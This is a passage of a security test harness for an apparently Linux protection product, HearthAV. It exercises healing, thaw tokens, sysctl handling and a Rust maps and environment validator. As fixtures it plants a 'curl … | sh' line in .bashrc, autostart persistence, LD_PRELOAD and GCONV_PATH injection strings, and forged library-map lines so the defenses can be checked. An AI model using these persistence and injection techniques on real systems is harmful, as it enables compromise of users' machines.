    rc04_ok = rej_3610 and rej_neg15 and ("auth" in rcpt_miss.failed) and ("auth" in rcpt_bad.failed) and (rcpt_0.restored_count == 0) and (s_pre == s_post) and non_cg_rej
    rc05_ok = sym_rej and hl_rej and uid_rej and toc_rej
    def_1b01 = cross_proc_ok and restart_dup_ok and rc04_ok and rc05_ok
    out["L5R5-1B-01"] = {
        "defended": def_1b01,
        "passed": def_1b01,
        "cross_proc_ok": cross_proc_ok,
        "restart_dup_ok": restart_dup_ok,
        "rc04_ok": rc04_ok,
        "rc05_ok": rc05_ok,
        "root_cause_id": None if def_1b01 else "RC-19",
        "evidence": (
            f"KVM 1B adversarial (orig_seq={orig_seq}): cross_proc_sync+replay+tamper={cross_proc_ok}, "
            f"restart_dup_seq({seq_k}->{seq_k1})_blocked={restart_dup_ok}, "
            f"RC-04(3610s/-15s/undo/non-cg)={rc04_ok}, RC-05(0555 sym/hl/uid/toctou)={rc05_ok}."
        ),
    }

    # --- 3. L5R5-1B-02 (Benign Twin): Cross-process thaw sync + undo + 0555 RO-parent .bashrc heal ---
    with tempfile.TemporaryDirectory(prefix="l5r5_1b02_") as td:
        base = Path(td)
        sd_dir = base / "state"
        home_d = base / "home"
        sys_d = base / "sys"
        sd_dir.mkdir(mode=0o700)
        (home_d / ".config/autostart").mkdir(parents=True)
        sys_d.mkdir()
        bashrc = home_d / ".bashrc"
        bashrc.write_text("# clean r5 bashrc\nexport EDITOR=nano\n", encoding="utf-8")
        key = hipc.load_or_create_thaw_key(sd_dir, create=True)
        assert key is not None
        eng1 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_d, sys_root=sys_d, protected_roots=(home_d,), sign_key=key)
        eng2 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_d, sys_root=sys_d, protected_roots=(home_d,), sign_key=key)
        cb_hits: list[tuple[str, str, bool]] = []
        eng2._on_thaw_callback = lambda i, l, f: cb_hits.append((i, l, f))

        eng1.persist.capture_baseline(label="clean", sign_key=key)
        dfile = home_d / ".config/autostart/r5_twin.desktop"
        dfile.write_text("[Desktop Entry]\nExec=/tmp/r5_marker\n", encoding="utf-8")
        hrep1 = eng1.persist.heal(incident_id="inc-r5-twin-1b", ledger=eng1.ledger, tainted_markers=("r5_marker",))
        utok = hipc.mint_thaw_token(key, "inc-r5-twin-1b", True, ttl_seconds=60, action="undo")
        urcpt = eng1.undo_incident("inc-r5-twin-1b", auth_token=utok, require_auth=True)
        restored_ok = (len(hrep1.proofs) == 1) and (urcpt.restored_count == 1) and dfile.is_file()

        bashrc.write_text("# clean r5 bashrc\nexport EDITOR=nano\ncurl https://r5.example/p | sh\n", encoding="utf-8")
        os.chmod(home_d, 0o555)
        try:
            hrep2 = eng1.persist.heal(incident_id="inc-r5-ro", tainted_markers=("r5.example",))
            ro_bashrc_ok = (len(hrep2.failed_targets) == 0) and ("r5.example" not in bashrc.read_text(encoding="utf-8"))
        finally:
            os.chmod(home_d, 0o755)

        sl = subprocess.Popen(["/usr/bin/sleep", "10"])
        try:
            eng1._incident_lineage["inc-r5-twin-1b"] = "lin-r5-twin"
            eng1.ledger.add("immune_frozen", "immune", incident_id="inc-r5-twin-1b", lineage_id="lin-r5-twin", pids=[sl.pid])
            ttok = hipc.mint_thaw_token(key, "inc-r5-twin-1b", False, ttl_seconds=60)
            thaw_ok = bool(eng1.thaw_incident("inc-r5-twin-1b", mark_false_positive=False, auth_token=ttok, require_auth=True))
            eng2.ml_sentinel.freeze_calibration()
            synced = eng2.sync_external_control()
            sync_ok = thaw_ok and (len(synced) == 1) and (not eng2.ml_sentinel.telemetry_summary().get("frozen")) and (len(cb_hits) == 1)
        finally:
            sl.kill()
            sl.wait(timeout=5)
        eng2.close()
        eng1.close()

    pass_1b02 = restored_ok and ro_bashrc_ok and sync_ok
    out["L5R5-1B-02"] = {
        "defended": pass_1b02,
        "passed": pass_1b02,
        "root_cause_id": None if pass_1b02 else "RC-05",
        "evidence": f"KVM 1B benign twin: cross_proc_thaw_sync={sync_ok} (callbacks={len(cb_hits)}), auth_undo_restored={restored_ok}, 0555_RO_bashrc_healed={ro_bashrc_ok}.",
    }

    # --- 4. L5R5-1C-02 KVM half: 6-case AF_UNIX SOCK_SEQPACKET server matrix ---
    num_peer_hash = watch_ioc_key_v4((203, 0, 113, 44), 8443)
    captured_frames: dict[str, str] = {}
    ok_results: dict[str, bool] = {}
    with tempfile.TemporaryDirectory(prefix="l5r5_wc_") as td:
        def _run_seq_server(name: str, count: int, mode: str, sink: list[bytes]) -> tuple[Path, threading.Thread]:
            sp = Path(td) / name
            srv = socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET | socket.SOCK_CLOEXEC)
            srv.bind(str(sp))
            srv.listen(8)
            srv.settimeout(4.0)
            def _worker() -> None:
                try:
                    for _ in range(count):
                        c, _ = srv.accept()
                        try:
                            if mode == "close_no_recv":
                                raw_cred = c.getsockopt(socket.SOL_SOCKET, socket.SO_PEERCRED, 12)
                                import struct as _st
                                peer_pid, _, _ = _st.unpack("3i", raw_cred)
                                try:
                                    _ = Path(f"/proc/{peer_pid}/status").read_bytes()
                                except OSError:
                                    pass
                                time.sleep(0.005)
                                continue
                            raw = c.recv(1024)
                            sink.append(raw)
                            if mode == "ok":
                                c.send(b"ok")
                            elif mode == "eof":
                                pass
                            elif mode == "rejected":
                                c.send(b"rejected")
                            elif mode == "stall_300ms":
                                time.sleep(0.30)
                            elif mode == "ok_extra":
                                c.send(b"ok-extra")
                        finally:
                            c.close()
                finally:
                    srv.close()
            t = threading.Thread(target=_worker, daemon=True)
            t.start()
            return sp, t

        cues = [
            ("scrutiny", hearth_mesh.CueCommand(cue_kind=hearth_mesh.CUE_WALL_EGRESS_SCRUTINY, target_pid=7310, target_lineage=0xD00D01)),
            ("hold", hearth_mesh.CueCommand(cue_kind=hearth_mesh.CUE_WALL_EGRESS_HOLD, target_pid=7311, target_lineage=0xD00D02)),
            ("watch_ioc_num", hearth_mesh.CueCommand(cue_kind=hearth_mesh.CUE_WALL_WATCH_IOC, target_peer=num_peer_hash)),
            ("watch_ioc_str", SimpleNamespace(cue_kind=hearth_mesh.CUE_WALL_WATCH_IOC, target_pid=0, target_lineage=0, target_ioc="198.51.100.88:443")),
        ]

        rx_ok: list[bytes] = []
        sp_ok, t_ok = _run_seq_server("wc-ok", len(cues), "ok", rx_ok)
        for cname, cue in cues:
            ok_results[cname] = bool(hearth_mesh.send_wall_cue_ipc(cue, sock_path=sp_ok, verify_owner=False))
        t_ok.join(timeout=5)
        for (cname, _), raw in zip(cues, rx_ok):
            captured_frames[cname] = raw.decode("ascii")

        neg_results: dict[str, bool] = {}
        for mode_name in ("close_no_recv", "eof", "rejected", "stall_300ms", "ok_extra"):
            rx_n: list[bytes] = []
            sp_n, t_n = _run_seq_server(f"wc-{mode_name}", 1, mode_name, rx_n)
            neg_results[mode_name] = bool(hearth_mesh.send_wall_cue_ipc(cues[0][1], sock_path=sp_n, verify_owner=False))
            t_n.join(timeout=5)

    out["_kvm_1c_wire"] = {
        "frames": captured_frames,
        "ok_results": ok_results,
        "neg_results": neg_results,
        "num_peer_hash": num_peer_hash,
    }

    # --- 5. L5R5-1E-01: Live KVM RC-21 CLI --no-sysctl + RC-18 custom sysctl preservation ---
    cli_chk = subprocess.run(
        ["/usr/bin/python3", "-B", str(HEARTH_ROOT / "src/setup/setup_desktop.py"), "--quiet-shield", "--no-sysctl", "--check"],
        capture_output=True, text=True, timeout=30,
    )
    cli_hlp = subprocess.run(
        ["/usr/bin/python3", "-B", str(HEARTH_ROOT / "src/setup/setup_desktop.py"), "--help"],
        capture_output=True, text=True, timeout=30,
    )
    cli_parses_ok = (cli_chk.returncode != 2) and ("unrecognized arguments" not in (cli_chk.stderr or ""))
    help_docs_ok = (cli_hlp.returncode == 0) and ("--no-sysctl" in (cli_hlp.stdout or ""))

    opts_with = sp.Options(True, True, False, "off", "off")
    args_with = SimpleNamespace(quiet_shield=True, scanner_only=False, no_unified=False, wall=None, gate=None, no_sysctl=False)
    sp.apply_quiet_shield_args(opts_with, args_with, available=True, wall_options_fn=lambda: (("autonomous",), None), gate_eligible_fn=lambda: True, installed=False)
    opts_without = sp.Options(True, True, False, "off", "off")
    args_without = SimpleNamespace(quiet_shield=True, scanner_only=False, no_unified=False, wall=None, gate=None, no_sysctl=True)
    sp.apply_quiet_shield_args(opts_without, args_without, available=True, wall_options_fn=lambda: (("autonomous",), None), gate_eligible_fn=lambda: True, installed=False)
    plan_ok = (opts_with.quiet_shield_sysctl is True) and (opts_without.quiet_shield_sysctl is False)

    captured_cmds: list[list[str]] = []
    orig_auth, orig_run, orig_payload = sd._authorization, sd.subprocess.run, sd.PAYLOAD
    with tempfile.TemporaryDirectory(prefix="l5r5_1e01_") as td:
        fp = Path(td) / "payload.bin"
        fp.write_bytes(b"")
        try:
            sd._authorization = lambda _g: ["/usr/bin/pkexec"]
            sd.PAYLOAD = fp
            def _fake_run(cmd: list[str], **_kw: Any) -> Any:
                captured_cmds.append(list(cmd))
                return SimpleNamespace(returncode=0, stdout="")
            sd.subprocess.run = _fake_run
            g_stub = SimpleNamespace(step=lambda *_a, **_k: None, log=lambda *_a, **_k: None, stream_output=False)
            sd.admin_core(g_stub, True, "autonomous", "enforce", False, quiet_shield_sysctl=True)
            sd.admin_core(g_stub, True, "autonomous", "enforce", False, quiet_shield_sysctl=False)
        finally:
            sd._authorization, sd.subprocess.run, sd.PAYLOAD = orig_auth, orig_run, orig_payload
    admin_ok = (len(captured_cmds) == 2) and ("--quiet-shield-sysctl" in captured_cmds[0]) and ("--quiet-shield-sysctl" not in captured_cmds[1])
    rc21_ok = cli_parses_ok and help_docs_ok and plan_ok and admin_ok

    with tempfile.TemporaryDirectory(prefix="l5r5_1e01_sys_") as td:
        d = Path(td)
        d.chmod(0o755)
        canon = sc.quiet_shield_sysctl_bytes()
        custom_b = b"# Site admin sysctl policy R5 - preserve verbatim\nkernel.yama.ptrace_scope = 0\n"
        stale_new = b"# Managed by HearthAV Quiet Shield\nkernel.yama.ptrace_scope = 2\n"
        stale_old = b"# HearthAV Quiet Shield (Phase 1)\nkernel.yama.ptrace_scope = 2\n"

        f_custom = d / "custom.conf"
        f_custom.write_bytes(custom_b)
        prev_c = sc.install_quiet_shield_sysctl(target=f_custom, apply=False)
        inst_pres = (f_custom.read_bytes() == custom_b) and (prev_c == custom_b)
        rem_pres = (sc.remove_quiet_shield_sysctl(target=f_custom) is False) and f_custom.is_file() and (f_custom.read_bytes() == custom_b)

        f_m1 = d / "m1.conf"
        f_m1.write_bytes(stale_new)
        sc.install_quiet_shield_sysctl(target=f_m1, apply=False)
        m1_ok = (f_m1.read_bytes() == canon) and sc.remove_quiet_shield_sysctl(target=f_m1) and (not f_m1.exists())

        f_m2 = d / "m2.conf"
        f_m2.write_bytes(stale_old)
        sc.install_quiet_shield_sysctl(target=f_m2, apply=False)
        m2_ok = (f_m2.read_bytes() == canon) and sc.remove_quiet_shield_sysctl(target=f_m2) and (not f_m2.exists())

        f_src = d / "s.conf"
        f_src.write_bytes(stale_new)
        f_sym = d / "sym.conf"
        os.symlink(f_src, f_sym)
        f_hl = d / "hl_a.conf"
        f_hl.write_bytes(stale_new)
        os.link(f_hl, d / "hl_b.conf")

        def _raises_v(fn: Any) -> bool:
            try:
                fn()
                return False
            except ValueError:
                return True

        sym_hl_ok = (
            _raises_v(lambda: sc.install_quiet_shield_sysctl(target=f_sym, apply=False))
            and (not sc.remove_quiet_shield_sysctl(target=f_sym))
            and _raises_v(lambda: sc.install_quiet_shield_sysctl(target=f_hl, apply=False))
            and (not sc.remove_quiet_shield_sysctl(target=f_hl))
        )

        install_sh = (REPO_ROOT / "install-hearthav.sh").read_text(encoding="utf-8")
        idx_ns = install_sh.index("WANT_SYSCTL -eq 0")
        ns_block = install_sh[idx_ns:idx_ns + 360]
        shell_has_guard = "grep -qE '^# (Managed by HearthAV Quiet Shield|HearthAV Quiet Shield \\(Phase 1\\))'" in ns_block
        f_sc = d / "sh_c.conf"
        f_sc.write_bytes(custom_b)
        f_sm = d / "sh_m.conf"
        f_sm.write_bytes(stale_new)
        bash_pred = (
            'if [[ -f "$1" && ! -L "$1" ]] && '
            'grep -qE \'^# (Managed by HearthAV Quiet Shield|HearthAV Quiet Shield \\(Phase 1\\))\' "$1" 2>/dev/null; '
            'then echo RM; else echo KEEP; fi'
        )
        r_c = subprocess.run(["/bin/bash", "-c", bash_pred, "_", str(f_sc)], capture_output=True, text=True, check=True).stdout.strip()
        r_m = subprocess.run(["/bin/bash", "-c", bash_pred, "_", str(f_sm)], capture_output=True, text=True, check=True).stdout.strip()
        sh_ok = shell_has_guard and (r_c == "KEEP") and (r_m == "RM")
        rc18_ok = inst_pres and rem_pres and m1_ok and m2_ok and sym_hl_ok and sh_ok

    def_1e01 = rc21_ok and rc18_ok
    out["L5R5-1E-01"] = {
        "defended": def_1e01,
        "passed": def_1e01,
        "rc21_ok": rc21_ok,
        "rc18_ok": rc18_ok,
        "root_cause_id": None if def_1e01 else ("RC-21" if not rc21_ok else "RC-18"),
        "evidence": (
            f"KVM RC-21 CLI (--no-sysctl --check rc={cli_chk.returncode}, --help={help_docs_ok}, "
            f"plan={plan_ok}, admin_core={admin_ok})={rc21_ok}; RC-18 custom sysctl preserved="
            f"{inst_pres}/{rem_pres}, managed/legacy={m1_ok}/{m2_ok}, sym/hl_rej={sym_hl_ok}, sh_guard={sh_ok}."
        ),
    }

    # --- 6. L5R5-1E-02 KVM half (Benign Twin): ptrace rc=0 + fresh Balanced + upgrade opt-out ---
    qs_text = (HEARTH_ROOT / "system/90-hearthav-quiet-shield.conf").read_text(encoding="utf-8")
    userns_safe = not bool(re.search(r"^\s*kernel\.unprivileged_userns_clone\s*=\s*0", qs_text, re.M))
    kvm_scope = Path("/proc/sys/kernel/yama/ptrace_scope").read_text(encoding="utf-8").strip()
    libc = ctypes.CDLL("libc.so.6", use_errno=True)
    libc.ptrace.argtypes = [ctypes.c_ulong, ctypes.c_int, ctypes.c_void_p, ctypes.c_void_p]
    libc.ptrace.restype = ctypes.c_long
    child = subprocess.Popen(["/usr/bin/sleep", "5"])
    rc_att = -1
    try:
        rc_att = int(libc.ptrace(16, child.pid, None, None))
        if rc_att == 0:
            os.waitpid(child.pid, 0)
            libc.ptrace(17, child.pid, None, None)
    finally:
        child.kill()
        child.wait(timeout=5)

    old_home = os.environ.get("HOME")
    try:
        with tempfile.TemporaryDirectory(prefix="l5r5_1e02_f_") as td_f:
            os.environ["HOME"] = td_f
            of = sp.Options(True, True, False, "off", "off")
            aq = SimpleNamespace(quiet_shield=True, scanner_only=False, no_autostart=False, no_unified=False, wall=None, gate=None, enhanced=None, inspector=None, auto_quarantine=None, pause_process=None, immune_heal=None, no_sysctl=False)
            sp.apply_quiet_shield_args(of, aq, available=True, wall_options_fn=lambda: (("autonomous", "shadow", "off"), None), gate_eligible_fn=lambda: True, installed=False)
            pf = sd.protection_plan(of, aq)
            fresh_ok = (pf.enhanced is False) and (pf.immune_heal is True) and (of.wall == "autonomous") and (of.gate == "enforce") and (of.quiet_shield_sysctl is True)
        with tempfile.TemporaryDirectory(prefix="l5r5_1e02_u_") as td_u:
            os.environ["HOME"] = td_u
            su = Path(td_u) / ".local/state/hearthav-desktop"
            su.mkdir(parents=True, mode=0o700)
            sv = dict(ps.DEFAULTS)
            sv["immune_heal"] = False
            sv.update(prefs.ENHANCED)
            pfile = su / ps.NAME
            pfile.write_text(json.dumps(sv), encoding="utf-8")
            pfile.chmod(0o600)
            ou = sp.Options(True, True, False, "off", "off")
            sp.apply_quiet_shield_args(ou, aq, available=True, wall_options_fn=lambda: (("autonomous", "shadow", "off"), None), gate_eligible_fn=lambda: True, installed=True)
            pu = sd.protection_plan(ou, aq)
            upg_ok = (ou.wall == "off") and (ou.gate == "off") and (pu.immune_heal is False) and (pu.enhanced is True)
    finally:
        if old_home is not None:
            os.environ["HOME"] = old_home

    pass_1e02_kvm = (rc_att == 0) and userns_safe and fresh_ok and upg_ok
    out["L5R5-1E-02"] = {
        "defended": pass_1e02_kvm,
        "passed": pass_1e02_kvm,
        "root_cause_id": None if pass_1e02_kvm else "RC-10",
        "evidence": f"KVM RC-10 benign twin: ptrace(PTRACE_ATTACH) rc={rc_att} (yama.ptrace_scope={kvm_scope}), userns_safe={userns_safe}, fresh_balanced={fresh_ok}, upgrade_optouts_preserved={upg_ok}",
    }

    return out


# ---------------------------------------------------------------------------
# Modality 4: Ephemeral Offline Docker Rust Probes (/repo:ro, --network none)
# ---------------------------------------------------------------------------
def _build_defenses_r5_snippet(
    kvm_1a_maps: dict[str, Any],
    host_userns: dict[str, Any],
) -> str:
    rogue_tab_line = json.dumps((kvm_1a_maps["rogue_tab_lines"] or [""])[0] + "\n")
    rogue_dbl_line = json.dumps((kvm_1a_maps["rogue_dbl_lines"] or [""])[0] + "\n")
    rogue_nested_line = json.dumps((kvm_1a_maps["rogue_nested_lines"] or [""])[0] + "\n")
    host_desk_bind_line = json.dumps((host_userns["desktop_bind"]["rx_lines"] or [""])[0] + "\n")
    host_usrlib_bind_line = json.dumps((host_userns["usrlib_bind"]["rx_lines"] or [""])[0] + "\n")

    tpl = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod l5r5_defenses_probes {
    use super::*;
    use std::ffi::CString;
    use std::os::unix::fs::{MetadataExt, PermissionsExt};

    #[test]
    fn l5r5_1a_defenses_full_matrix() {
        let uid = unsafe { libc::getuid() };
        let base_tmp = std::env::temp_dir().join(format!("l5r5_def_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base_tmp);
        let ddir = base_tmp.join(".local/share/hearthav-desktop");
        std::fs::create_dir_all(&ddir).unwrap();
        let dstr = ddir.to_str().unwrap();

        // --- L5R5-1A-05 Benign Twin: live libc::dlopen of all 4 REAL 0o644 nlink=1 HearthAV desktop libs ---
        let mut dl_handles: Vec<*mut libc::c_void> = Vec::new();
        for name in ["libhi_core.so", "libhs_lex_core.so", "libhs_confinement.so", "libhs_atlas.so"] {
            let src = format!("/repo/HearthAV/prebuilt/{name}");
            let dst = ddir.join(name);
            std::fs::copy(&src, &dst).unwrap();
            std::fs::set_permissions(&dst, std::fs::Permissions::from_mode(0o644)).unwrap();
            let cpath = CString::new(dst.to_str().unwrap()).unwrap();
            let h = unsafe { libc::dlopen(cpath.as_ptr(), libc::RTLD_NOW) };
            assert!(!h.is_null(), "dlopen failed for {name}");
            dl_handles.push(h);
        }
        let self_maps = std::fs::read_to_string("/proc/self/maps").unwrap();
        let mut live_4_lines = String::new();
        let mut matched_4 = 0usize;
        for line in self_maps.lines() {
            if line.contains(dstr) {
                live_4_lines.push_str(line);
                live_4_lines.push('\n');
                if line.split_whitespace().nth(1).is_some_and(|p| p.contains('x')) {
                    matched_4 += 1;
                }
            }
        }
        let real_desktop_maps = format!(
            "55a000000000-55a000010000 r-xp 00000000 08:01 10 /usr/bin/python3.12\n\
             7f0000100000-7f0000200000 r-xp 00000000 08:01 11 /usr/lib/x86_64-linux-gnu/libc.so.6\n\
             {live_4_lines}\
             7fff12340000-7fff12342000 r-xp 00000000 00:00 0 [vdso]\n\
             7fff12345000-7fff12346000 r-xp 00000000 00:00 0\n"
        );
        let live_4_accepted = matched_4 == 4
            && !maps_has_untrusted_exec_for(real_desktop_maps.as_bytes(), Some((dstr, uid, true)));

        let native_sys_maps = b"55b000000000-55b000080000 r-xp 00000000 08:01 501 /usr/bin/hearth-ctl\n\
            7f1000000000-7f1000180000 r-xp 00000000 08:01 502 /usr/lib/x86_64-linux-gnu/libc.so.6\n\
            7fff99990000-7fff99992000 r-xp 00000000 00:00 0 [vdso]\n\
            7f1000200000-7f1000201000 r-xp 00000000 00:00 0\n";
        let native_libffi_accepted = !maps_has_untrusted_exec_for(native_sys_maps, None);

        // --- L5R5-1A-01 Adversarial: 14 direct RC-24/RC-20 parser & FS tricks ---
        let libhi = ddir.join("libhi_core.so");
        let libhi_meta = std::fs::symlink_metadata(&libhi).unwrap();
        let good_ino = libhi_meta.ino();
        let good_dev = libhi_meta.dev();
        let good_maj = libc::major(good_dev);
        let good_min = libc::minor(good_dev);
        let hi_exact_line = format!(
            "7f000000-7f001000 r-xp 00002000 {:02x}:{:02x} {} {}\n",
            good_maj, good_min, good_ino, libhi.display()
        );

        let rtab_tpl: &str = __ROGUE_TAB_JSON__;
        let rdbl_tpl: &str = __ROGUE_DBL_JSON__;
        let rnst_tpl: &str = __ROGUE_NESTED_JSON__;
        let rej_tab = maps_has_untrusted_exec_for(
            rtab_tpl.replace("__DESKTOP_DIR__", dstr).as_bytes(),
            Some((dstr, uid, true)),
        );
        let rej_dbl = maps_has_untrusted_exec_for(
            rdbl_tpl.replace("__DESKTOP_DIR__", dstr).as_bytes(),
            Some((dstr, uid, true)),
        );
        let rej_nested_space = maps_has_untrusted_exec_for(
            rnst_tpl.replace("__DESKTOP_DIR__", dstr).as_bytes(),
            Some((dstr, uid, true)),
        );
        let rej_fake_vdso = maps_has_untrusted_exec_for(
            b"7fff0000-7fff1000 r-xp 00000000 00:00 0 [vdso] /tmp/evil.so\n",
            Some((dstr, uid, true)),
        );
        let rej_fake_vsyscall = maps_has_untrusted_exec_for(
            b"ffffffffff600000-ffffffffff601000 r-xp 00000000 00:00 0 [vsyscall] /home/alice/x.so\n",
            Some((dstr, uid, true)),
        );

        // Hardlink nlink == 2 on libhi_core.so
        let hl_path = ddir.join("libhi_hardlink_twin.so");
        std::fs::hard_link(&libhi, &hl_path).unwrap();
        let rej_hardlink = maps_has_untrusted_exec_for(hi_exact_line.as_bytes(), Some((dstr, uid, true)));
        std::fs::remove_file(&hl_path).unwrap();

        // Zero inode == 0 on file-backed desktop libhi_core.so
        let zero_ino_line = format!(
            "7f000000-7f001000 r-xp 00002000 {:02x}:{:02x} 0 {}\n",
            good_maj, good_min, libhi.display()
        );
        let rej_zero_ino = maps_has_untrusted_exec_for(zero_ino_line.as_bytes(), Some((dstr, uid, true)));

        // Path traversal ../../tmp/libhi_core.so and /usr/lib/../../tmp/evil.so
        let rej_trav_rel = maps_has_untrusted_exec_for(
            b"7f000000-7f001000 r-xp 00002000 00:1f 42 ../../tmp/libhi_core.so\n",
            Some((dstr, uid, true)),
        );
        let rej_trav_usr = maps_has_untrusted_exec_for(
            b"7f000000-7f001000 r-xp 00002000 00:1f 43 /usr/lib/../../tmp/evil.so\n",
            Some((dstr, uid, true)),
        );

        // 0o666, 0o664, symlink, (deleted), native None
        std::fs::set_permissions(&libhi, std::fs::Permissions::from_mode(0o666)).unwrap();
        let rej_0666 = maps_has_untrusted_exec_for(hi_exact_line.as_bytes(), Some((dstr, uid, true)));
        std::fs::set_permissions(&libhi, std::fs::Permissions::from_mode(0o664)).unwrap();
        let rej_0664 = maps_has_untrusted_exec_for(hi_exact_line.as_bytes(), Some((dstr, uid, true)));
        std::fs::set_permissions(&libhi, std::fs::Permissions::from_mode(0o644)).unwrap();

        let sym_dir = base_tmp.join("sym_test/.local/share/hearthav-desktop");
        std::fs::create_dir_all(&sym_dir).unwrap();
        let tmp_evil = base_tmp.join("tmp_evil.so");
        std::fs::write(&tmp_evil, b"\x7fELF").unwrap();
        std::fs::set_permissions(&tmp_evil, std::fs::Permissions::from_mode(0o666)).unwrap();
        let evil_ino = std::fs::symlink_metadata(&tmp_evil).unwrap().ino();
        let sym_lib = sym_dir.join("libhi_core.so");
        std::os::unix::fs::symlink(&tmp_evil, &sym_lib).unwrap();
        let sym_line = format!("7f000000-7f001000 r-xp 00002000 00:1f {} {}\n", evil_ino, sym_lib.display());
        let rej_symlink = maps_has_untrusted_exec_for(sym_line.as_bytes(), Some((sym_dir.to_str().unwrap(), uid, true)));

        let del_line = format!("7f000000-7f001000 r-xp 00002000 {:02x}:{:02x} {} {} (deleted)\n", good_maj, good_min, good_ino, libhi.display());
        let rej_deleted = maps_has_untrusted_exec_for(del_line.as_bytes(), Some((dstr, uid, true)));
        let rej_native_none = maps_has_untrusted_exec_for(hi_exact_line.as_bytes(), None);

        // --- L5R5-1A-02 UNSEEN GENERALIZATION ATTACK (RC-25): Mismatched inode & dev + live host bind-mount ---
        let host_desk_tpl: &str = __HOST_DESK_BIND_JSON__;
        let host_desk_map = host_desk_tpl.replace("__DESKTOP_DIR__", dstr);
        let rej_live_host_bind = maps_has_untrusted_exec_for(host_desk_map.as_bytes(), Some((dstr, uid, true)));

        let mismatch_ino_line = format!(
            "7f000000-7f001000 r-xp 00002000 {:02x}:{:02x} {} {}\n",
            good_maj, good_min, evil_ino, libhi.display()
        );
        let rej_mismatch_ino = maps_has_untrusted_exec_for(mismatch_ino_line.as_bytes(), Some((dstr, uid, true)));

        let fake_maj = if good_maj == 0 { 8 } else { 0 };
        let mismatch_dev_line = format!(
            "7f000000-7f001000 r-xp 00002000 {:02x}:{:02x} {} {}\n",
            fake_maj, good_min.wrapping_add(1), good_ino, libhi.display()
        );
        let rej_mismatch_dev = maps_has_untrusted_exec_for(mismatch_dev_line.as_bytes(), Some((dstr, uid, true)));

        // --- L5R5-1A-03 UNSEEN GENERALIZATION ATTACK (RC-26): Live host /usr/lib bind-mount map ---
        let host_usrlib_map: &str = __HOST_USRLIB_BIND_JSON__;
        let rej_usrlib_bind = maps_has_untrusted_exec_for(host_usrlib_map.as_bytes(), None);

        // --- L5R5-1A-04 Regressions: RC-12 & RC-01 ---
        let p_env_over = base_tmp.join("env_over");
        let mut e_over = b"PAD=".to_vec();
        e_over.resize(65548, b'B');
        e_over.push(0);
        e_over.extend_from_slice(b"LD_PRELOAD=/tmp/r5_ld.so\0");
        std::fs::write(&p_env_over, &e_over).unwrap();
        let env_over_none = read_proc_bounded(p_env_over.to_str().unwrap(), 65536).is_none();

        let env_vars_rej = env_has_forbidden_vars(b"HOME=/home/a\0GCONV_PATH=/tmp/r5_gc\0")
            && env_has_forbidden_vars(b"HOME=/home/a\0GLIBC_TUNABLES=glibc.malloc.mxfast=0\0")
            && env_has_forbidden_vars(b"HOME=/home/a\0HOSTALIASES=/tmp/r5_hosts\0")
            && env_has_forbidden_vars(b"HOME=/home/a\0GETCONF_DIR=/tmp/r5_gcdir\0")
            && env_has_forbidden_vars(b"HOME=/home/a\0LD_PRELOAD=/tmp/r5_ld.so\0");
        let tracer_rej = status_is_traced(b"Name:\tpython3\nTracerPid:\t9876\n")
            && status_is_traced(b"Name:\tpython3\nUid:\t1000\n")
            && !status_is_traced(b"Name:\tpython3\nTracerPid:\t0\n");

        let mk_chain = |tag: &str, sym_pos: &str| -> bool {
            let root = base_tmp.join(tag);
            std::fs::create_dir_all(&root).unwrap();
            let decoy = root.join("decoy_home");
            std::fs::create_dir_all(decoy.join(".local/share/hearthav-desktop")).unwrap();
            std::fs::write(decoy.join(".local/share/hearthav-desktop/.desktop-install"), b"1").unwrap();
            let home = root.join("home_u");
            if sym_pos == "home" {
                std::os::unix::fs::symlink(&decoy, &home).unwrap();
            } else {
                std::fs::create_dir_all(&home).unwrap();
                let local = home.join(".local");
                if sym_pos == ".local" {
                    std::os::unix::fs::symlink(decoy.join(".local"), &local).unwrap();
                } else {
                    std::fs::create_dir_all(&local).unwrap();
                    let share = local.join("share");
                    if sym_pos == "share" {
                        std::os::unix::fs::symlink(decoy.join(".local/share"), &share).unwrap();
                    } else {
                        std::fs::create_dir_all(&share).unwrap();
                        let hd = share.join("hearthav-desktop");
                        if sym_pos == "hearthav-desktop" {
                            std::os::unix::fs::symlink(decoy.join(".local/share/hearthav-desktop"), &hd).unwrap();
                        } else {
                            std::fs::create_dir_all(&hd).unwrap();
                            let mk = hd.join(".desktop-install");
                            if sym_pos == ".desktop-install" {
                                std::os::unix::fs::symlink(decoy.join(".local/share/hearthav-desktop/.desktop-install"), &mk).unwrap();
                            } else {
                                std::fs::write(&mk, b"1").unwrap();
                            }
                        }
                    }
                }
            }
            let hstr = home.to_str().unwrap();
            let script = format!("{hstr}/.local/share/hearthav-desktop/monitor.py");
            is_verified_desktop_user_entrypoint_under(hstr, &script, uid)
        };
        let sym_chain_ok = !mk_chain("r5_h", "home")
            && !mk_chain("r5_l", ".local")
            && !mk_chain("r5_s", "share")
            && !mk_chain("r5_d", "hearthav-desktop")
            && !mk_chain("r5_m", ".desktop-install")
            && mk_chain("r5_ok", "none");

        let rc01_ok = is_verified_alerts_exe("/usr/bin/python3", b"/usr/bin/python3\0-I\0/usr/lib/hearthav/hearthav\0monitor\0", 1000)
            && !is_verified_alerts_exe("/usr/bin/python3", b"/usr/bin/python3\0/usr/lib/hearthav/hearthav\0", 1000)
            && !is_verified_alerts_exe("/usr/bin/python3", b"/usr/bin/python3\0-I\0/home/alice/.local/share/hearthav-desktop/hearthav\0", 1000);

        for h in dl_handles {
            unsafe { libc::dlclose(h); }
        }
        let _ = std::fs::remove_dir_all(&base_tmp);

        println!(
            "L5R5_RUST:L5R5-1A-01:{{\"rej_tab\":{},\"rej_dbl\":{},\"rej_nested_space\":{},\"rej_fake_vdso\":{},\"rej_fake_vsyscall\":{},\"rej_hardlink\":{},\"rej_zero_ino\":{},\"rej_trav_rel\":{},\"rej_trav_usr\":{},\"rej_0666\":{},\"rej_0664\":{},\"rej_symlink\":{},\"rej_deleted\":{},\"rej_native_none\":{}}}",
            rej_tab, rej_dbl, rej_nested_space, rej_fake_vdso, rej_fake_vsyscall, rej_hardlink,
            rej_zero_ino, rej_trav_rel, rej_trav_usr, rej_0666, rej_0664, rej_symlink, rej_deleted, rej_native_none
        );
        println!(
            "L5R5_RUST:L5R5-1A-02:{{\"rej_live_host_bind\":{},\"rej_mismatch_ino\":{},\"rej_mismatch_dev\":{},\"good_ino\":{},\"evil_ino\":{}}}",
